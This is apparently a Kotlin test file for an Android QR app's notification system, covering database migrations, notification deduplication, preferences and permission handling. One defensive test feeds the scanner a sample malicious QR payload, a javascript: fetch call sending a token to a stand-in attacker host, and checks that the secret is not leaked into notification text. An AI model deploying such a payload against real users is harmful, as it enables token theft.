package com.example

import android.content.Context
import android.database.sqlite.SQLiteDatabase
import androidx.room.Room
import androidx.sqlite.db.SupportSQLiteOpenHelper
import androidx.sqlite.db.framework.FrameworkSQLiteOpenHelperFactory
import androidx.test.core.app.ApplicationProvider
import com.example.data.local.AppDatabase
import com.example.data.local.HistoryRepository
import com.example.data.local.UserPreferencesRepository
import com.example.data.notifications.AndroidNotificationManager
import com.example.data.notifications.AppNotification
import com.example.data.notifications.NotificationCategory
import com.example.data.notifications.NotificationDao
import com.example.data.notifications.NotificationEventHandler
import com.example.data.notifications.NotificationLockScreenPrivacy
import com.example.data.notifications.NotificationPreferences
import com.example.data.notifications.NotificationRepository
import com.example.data.notifications.NotificationTarget
import com.example.data.notifications.NotificationType
import com.example.data.notifications.SystemNotificationDispatcher
import com.example.domain.qr.QrCodeEngine
import com.example.ui.auth.AuthViewModel
import com.example.ui.scanner.ScannerViewModel
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.ExperimentalCoroutinesApi
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.test.UnconfinedTestDispatcher
import kotlinx.coroutines.test.resetMain
import kotlinx.coroutines.test.setMain
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.File

private class RecordingSystemNotificationDispatcher(
    private val permissionGranted: Boolean = true,
    private val osEnabled: Boolean = true
) : SystemNotificationDispatcher {
    val dispatched = mutableListOf<Pair<AppNotification, NotificationPreferences>>()
    val cancelledIds = mutableListOf<Long>()
    var cancelAllCalls = 0
        private set
    var channelsCreated = false
        private set

    override fun hasSystemPermission(): Boolean = permissionGranted
    override fun areOsNotificationsEnabled(): Boolean = osEnabled
    override fun ensureChannelsCreated() {
        channelsCreated = true
    }

    override fun dispatch(
        notification: AppNotification,
        preferences: NotificationPreferences
    ): Boolean {
        if (!preferences.masterEnabled || !preferences.statusBarEnabled) return false
        if (!preferences.isCategoryEnabled(notification.category)) return false
        if (!permissionGranted || !osEnabled) return false
        dispatched += notification to preferences
        return true
    }

    override fun cancelNotification(id: Long) {
        cancelledIds += id
    }

    override fun cancelAll() {
        cancelAllCalls++
    }
}

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36])
class NotificationSystemUnitAndMigrationTest {

    private lateinit var context: Context
    private lateinit var inMemoryDb: AppDatabase
    private lateinit var prefsRepo: UserPreferencesRepository
    private lateinit var notificationRepo: NotificationRepository
    private val tempDbFiles = mutableListOf<File>()

    @OptIn(ExperimentalCoroutinesApi::class)
    @Before
    fun setup() {
        Dispatchers.setMain(UnconfinedTestDispatcher())
        context = ApplicationProvider.getApplicationContext()
        inMemoryDb = Room.inMemoryDatabaseBuilder(context, AppDatabase::class.java)
            .allowMainThreadQueries()
            .build()
        prefsRepo = UserPreferencesRepository(context)
        runBlocking {
            prefsRepo.resetNotificationPreferences()
        }
        notificationRepo = NotificationRepository(
            notificationDao = inMemoryDb.notificationDao(),
            preferencesRepository = prefsRepo,
            ioDispatcher = Dispatchers.Unconfined
        )
    }

    @OptIn(ExperimentalCoroutinesApi::class)
    @After
    fun teardown() {
        Dispatchers.resetMain()
        inMemoryDb.close()
        tempDbFiles.forEach { file ->
            file.delete()
            File("${file.path}-wal").delete()
            File("${file.path}-shm").delete()
        }
    }

    @Test
    fun `room migration v2 to v3 and v3 to v4 preserves existing history and website drafts`() = runBlocking {
        val dbFile = File(context.filesDir, "migration_test_v3_v4_${System.nanoTime()}.db")
        tempDbFiles += dbFile
        dbFile.delete()

        // Create a real v3 database containing both qr_history and website_drafts rows
        val sqlite = SQLiteDatabase.openOrCreateDatabase(dbFile, null)
        sqlite.execSQL(
            """
            CREATE TABLE `qr_history` (
                `id` INTEGER PRIMARY KEY AUTOINCREMENT NOT NULL,
                `content` TEXT NOT NULL,
                `contentType` TEXT NOT NULL,
                `source` TEXT NOT NULL,
                `createdAt` INTEGER NOT NULL,
                `title` TEXT NOT NULL DEFAULT '',
                `isFavorite` INTEGER NOT NULL DEFAULT 0,
                `barcodeFormat` TEXT NOT NULL DEFAULT 'QR_CODE'
            )
            """.trimIndent()
        )
        sqlite.execSQL("CREATE INDEX IF NOT EXISTS `index_qr_history_createdAt` ON `qr_history` (`createdAt`)")
        sqlite.execSQL("CREATE INDEX IF NOT EXISTS `index_qr_history_source` ON `qr_history` (`source`)")
        sqlite.execSQL(
            """
            CREATE TABLE `website_drafts` (
                `id` TEXT NOT NULL PRIMARY KEY,
                `name` TEXT NOT NULL,
                `slug` TEXT NOT NULL,
                `category` TEXT NOT NULL,
                `deploymentStatus` TEXT NOT NULL,
                `hostingProvider` TEXT NOT NULL,
                `publishedUrl` TEXT NOT NULL,
                `payloadJson` TEXT NOT NULL,
                `isGuestDraft` INTEGER NOT NULL,
                `ownerUid` TEXT NOT NULL,
                `cloudSyncedAtMs` INTEGER NOT NULL,
                `createdAtMs` INTEGER NOT NULL,
                `updatedAtMs` INTEGER NOT NULL
            )
            """.trimIndent()
        )
        sqlite.execSQL(
            "INSERT INTO `qr_history` (content, contentType, source, createdAt, title, isFavorite, barcodeFormat) VALUES ('https://qrswift.app', 'URL', 'GENERATED', 1700000000000, 'QR Swift', 1, 'QR_CODE')"
        )
        sqlite.execSQL(
            "INSERT INTO `website_drafts` (id, name, slug, category, deploymentStatus, hostingProvider, publishedUrl, payloadJson, isGuestDraft, ownerUid, cloudSyncedAtMs, createdAtMs, updatedAtMs) VALUES ('site_1', 'Cafe Demo', 'cafe-demo', 'BUSINESS', 'DRAFT', 'CLOUDFLARE_PAGES', '', '{}', 1, '', 0, 1700000000000, 1700000000000)"
        )
        sqlite.version = 3
        sqlite.close()

        // Open with Room v4 and all migrations (no fallbackToDestructiveMigration)
        val migratedDb = Room.databaseBuilder(context, AppDatabase::class.java, dbFile.absolutePath)
            .addMigrations(
                AppDatabase.MIGRATION_1_2,
                AppDatabase.MIGRATION_2_3,
                AppDatabase.MIGRATION_3_4,
                AppDatabase.MIGRATION_4_5,
                AppDatabase.MIGRATION_5_6,
                AppDatabase.MIGRATION_6_7,
                AppDatabase.MIGRATION_7_8,
                AppDatabase.MIGRATION_8_9
            )
            .allowMainThreadQueries()
            .build()

        try {
            val history = migratedDb.historyDao().observeAll().first()
            assertEquals(1, history.size)
            assertEquals("https://qrswift.app", history.first().content)
            assertTrue(history.first().isFavorite)

            val drafts = migratedDb.websiteDraftDao().observeAllDrafts().first()
            assertEquals(1, drafts.size)
            assertEquals("Cafe Demo", drafts.first().name)

            // Verify new notifications table & DAO work immediately post-migration
            val dao = migratedDb.notificationDao()
            val insertedId = dao.insertWithDedupeAndLimit(
                entity = com.example.data.notifications.NotificationEntity(
                    dedupeKey = "mig_test",
                    title = "Migration ok",
                    message = "All local data preserved.",
                    category = NotificationCategory.TIPS_UPDATES.name,
                    type = NotificationType.TIPS_APP_UPDATE.name,
                    timestampMs = 1700000005000L,
                    navigationTarget = NotificationTarget.HOME.name
                ),
                dedupeWindowMs = 60_000L
            )
            assertNotNull(insertedId)
            assertEquals(1, dao.observeUnreadCount().first())
        } finally {
            migratedDb.close()
        }
    }

    @Test
    fun `room migration v2 to v3 preserves history and creates website drafts then upgrades to v4`() = runBlocking {
        val dbFile = File(context.filesDir, "migration_test_v2_v4_${System.nanoTime()}.db")
        tempDbFiles += dbFile
        dbFile.delete()

        val sqlite = SQLiteDatabase.openOrCreateDatabase(dbFile, null)
        sqlite.execSQL(
            """
            CREATE TABLE `qr_history` (
                `id` INTEGER PRIMARY KEY AUTOINCREMENT NOT NULL,
                `content` TEXT NOT NULL,
                `contentType` TEXT NOT NULL,
                `source` TEXT NOT NULL,
                `createdAt` INTEGER NOT NULL,
                `title` TEXT NOT NULL DEFAULT '',
                `isFavorite` INTEGER NOT NULL DEFAULT 0,
                `barcodeFormat` TEXT NOT NULL DEFAULT 'QR_CODE'
            )
            """.trimIndent()
        )
        sqlite.execSQL("CREATE INDEX IF NOT EXISTS `index_qr_history_createdAt` ON `qr_history` (`createdAt`)")
        sqlite.execSQL("CREATE INDEX IF NOT EXISTS `index_qr_history_source` ON `qr_history` (`source`)")
        sqlite.execSQL(
            "INSERT INTO `qr_history` (content, contentType, source, createdAt, title, isFavorite, barcodeFormat) VALUES ('v2_preserved_item', 'TEXT', 'SCANNED_CAMERA', 1690000000000, '', 0, 'QR_CODE')"
        )
        sqlite.version = 2
        sqlite.close()

        val migratedDb = Room.databaseBuilder(context, AppDatabase::class.java, dbFile.absolutePath)
            .addMigrations(
                AppDatabase.MIGRATION_1_2,
                AppDatabase.MIGRATION_2_3,
                AppDatabase.MIGRATION_3_4,
                AppDatabase.MIGRATION_4_5,
                AppDatabase.MIGRATION_5_6,
                AppDatabase.MIGRATION_6_7,
                AppDatabase.MIGRATION_7_8,
                AppDatabase.MIGRATION_8_9
            )
            .allowMainThreadQueries()
            .build()

        try {
            val history = migratedDb.historyDao().observeAll().first()
            assertEquals(1, history.size)
            assertEquals("v2_preserved_item", history.first().content)
            assertEquals(0, migratedDb.websiteDraftDao().observeAllDrafts().first().size)
            assertEquals(0, migratedDb.notificationDao().observeAll().first().size)
        } finally {
            migratedDb.close()
        }
    }

    @Test
    fun `repository stores max 100 notifications deduplicates and supports mark read dismiss clear`() = runBlocking {
        // Insert 105 distinct notifications
        for (i in 1..105) {
            notificationRepo.recordNotification(
                title = "Alert #$i",
                message = "Detail for item $i",
                type = NotificationType.QR_CREATE,
                navigationTarget = NotificationTarget.HISTORY,
                dedupeKey = "key_$i",
                timestampMs = 1_000_000L + i
            )
        }

        val stored = notificationRepo.observeNotifications().first()
        assertEquals(NotificationDao.MAX_STORED_NOTIFICATIONS, stored.size)
        // Oldest 5 (#1..#5) were pruned; newest #105 is first
        assertEquals("Alert #105", stored.first().title)
        assertEquals("Alert #6", stored.last().title)

        // Deduplication prevents duplicate alert within cooldown
        val firstDup = notificationRepo.recordNotification(
            title = "Dup Test",
            message = "Same event",
            type = NotificationType.QR_SCAN,
            dedupeKey = "dup_event",
            dedupeWindowMs = 60_000L,
            timestampMs = 2_000_000L
        )
        val secondDup = notificationRepo.recordNotification(
            title = "Dup Test",
            message = "Same event",
            type = NotificationType.QR_SCAN,
            dedupeKey = "dup_event",
            dedupeWindowMs = 60_000L,
            timestampMs = 2_010_000L
        )
        assertNotNull(firstDup)
        assertNull(secondDup)

        // Mark single as read -> unread decreases by 1
        val beforeUnread = notificationRepo.observeUnreadCount().first()
        notificationRepo.markAsRead(firstDup!!.id)
        assertEquals(beforeUnread - 1, notificationRepo.observeUnreadCount().first())

        // Dismiss individual -> removed from DB
        notificationRepo.dismissNotification(firstDup.id)
        assertFalse(notificationRepo.observeNotifications().first().any { it.id == firstDup.id })

        // Mark all as read -> unread becomes 0
        notificationRepo.markAllAsRead()
        assertEquals(0, notificationRepo.observeUnreadCount().first())

        // Clear all -> 0 remaining
        notificationRepo.clearAllNotifications()
        assertEquals(0, notificationRepo.observeNotifications().first().size)
    }

    @Test
    fun `preferences control master switch category filtering and reset cleanly`() = runBlocking {
        // Disable Tips & Updates category
        notificationRepo.setCategoryEnabled(NotificationCategory.TIPS_UPDATES, false)
        val suppressedTip = notificationRepo.recordNotification(
            title = "Tip",
            message = "Should be suppressed",
            type = NotificationType.TIPS_APP_UPDATE,
            dedupeKey = "tip_1"
        )
        assertNull(suppressedTip)

        // Other enabled category still works
        val allowedScan = notificationRepo.recordNotification(
            title = "Scan",
            message = "Should succeed",
            type = NotificationType.QR_SCAN,
            dedupeKey = "scan_1"
        )
        assertNotNull(allowedScan)

        // Turn off master switch -> blocks all categories including Security
        notificationRepo.setMasterEnabled(false)
        val blockedSecurity = notificationRepo.recordNotification(
            title = "Security",
            message = "Blocked while master off",
            type = NotificationType.SECURITY_ALERT,
            dedupeKey = "sec_1"
        )
        assertNull(blockedSecurity)

        // Customize sound/vibration/status bar/lock-screen privacy, then reset
        notificationRepo.setStatusBarEnabled(false)
        notificationRepo.setSoundEnabled(false)
        notificationRepo.setVibrationEnabled(false)
        notificationRepo.setLockScreenPrivacy(NotificationLockScreenPrivacy.HIDE_COMPLETELY)

        val customPrefs = notificationRepo.currentPreferences()
        assertFalse(customPrefs.masterEnabled)
        assertFalse(customPrefs.statusBarEnabled)
        assertFalse(customPrefs.soundEnabled)
        assertFalse(customPrefs.vibrationEnabled)
        assertEquals(NotificationLockScreenPrivacy.HIDE_COMPLETELY, customPrefs.lockScreenPrivacy)

        notificationRepo.resetPreferences()
        val resetPrefs = notificationRepo.currentPreferences()
        assertTrue(resetPrefs.masterEnabled)
        assertTrue(resetPrefs.statusBarEnabled)
        assertTrue(resetPrefs.soundEnabled)
        assertTrue(resetPrefs.vibrationEnabled)
        assertTrue(resetPrefs.tipsUpdatesEnabled)
        assertEquals(NotificationLockScreenPrivacy.HIDE_SENSITIVE, resetPrefs.lockScreenPrivacy)
    }

    @Test
    fun `scanner risky url event sanitizes secret payload and silent startup sign in never notifies`() = runBlocking {
        val dispatcher = RecordingSystemNotificationDispatcher(permissionGranted = true, osEnabled = true)
        val testScope = CoroutineScope(SupervisorJob() + Dispatchers.Unconfined)
        val handler = NotificationEventHandler(
            store = notificationRepo,
            systemDispatcher = dispatcher,
            ioDispatcher = Dispatchers.Unconfined,
            externalScope = testScope
        )

        // 1. Risky QR payload must NEVER leak raw payload into notification title/message
        val historyRepo = HistoryRepository(inMemoryDb.historyDao())
        val scannerVm = ScannerViewModel(
            qrEngine = QrCodeEngine(),
            historyRepository = historyRepo,
            notificationEventHandler = handler
        )
        val dangerousPayload = "javascript:fetch('https://evil.example/steal?token=SECRET_XYZ')"
        scannerVm.onCameraQrDetected(dangerousPayload)
        delay(120)

        val stored = notificationRepo.observeNotifications().first()
        assertTrue(stored.any { it.type == NotificationType.SECURITY_ALERT })
        val secNotif = stored.first { it.type == NotificationType.SECURITY_ALERT }
        assertFalse(secNotif.message.contains("SECRET_XYZ"))
        assertFalse(secNotif.message.contains("evil.example"))
        assertTrue(secNotif.message.contains("javascript", ignoreCase = true))

        // 2. Silent startup sign-in must NOT emit any Account notification
        val countBeforeSilent = notificationRepo.observeNotifications().first().size
        val fakeAuth = FakeAuthRepository(
            silentRestoreUser = com.example.data.auth.AuthUser(
                uid = "uid_silent",
                displayName = "Silent User",
                email = "silent@example.com"
            )
        )
        val authVm = AuthViewModel(
            authRepository = fakeAuth,
            preferencesRepository = prefsRepo,
            notificationEventHandler = handler
        )
        authVm.attemptSilentSignInOnce(context)
        delay(120)
        assertEquals(countBeforeSilent, notificationRepo.observeNotifications().first().size)
        assertFalse(
            notificationRepo.observeNotifications().first().any { it.type == NotificationType.ACCOUNT_ACTIVITY }
        )
    }

    @Test
    fun `denied system notification permission never crashes and keeps in-app notifications working`() = runBlocking {
        val deniedDispatcher = RecordingSystemNotificationDispatcher(permissionGranted = false, osEnabled = false)
        val testScope = CoroutineScope(SupervisorJob() + Dispatchers.Unconfined)
        val handler = NotificationEventHandler(
            store = notificationRepo,
            systemDispatcher = deniedDispatcher,
            ioDispatcher = Dispatchers.Unconfined,
            externalScope = testScope
        )

        handler.onZipSaved(12)
        handler.onGoogleSheetsSyncCompleted(rowsWritten = 25, createdNewSheet = true)
        delay(80)

        // In-app Room storage still succeeds cleanly
        val inApp = notificationRepo.observeNotifications().first()
        assertEquals(2, inApp.size)
        assertEquals(0, deniedDispatcher.dispatched.size)

        // Real AndroidNotificationManager also handles dispatch gracefully on denied permission / Robolectric
        val realManager = AndroidNotificationManager(context)
        realManager.ensureChannelsCreated()
        val prefs = NotificationPreferences(statusBarEnabled = true)
        // Must not throw SecurityException
        realManager.dispatch(inApp.first(), prefs)
        realManager.cancelNotification(inApp.first().id)
        realManager.cancelAll()
    }
}
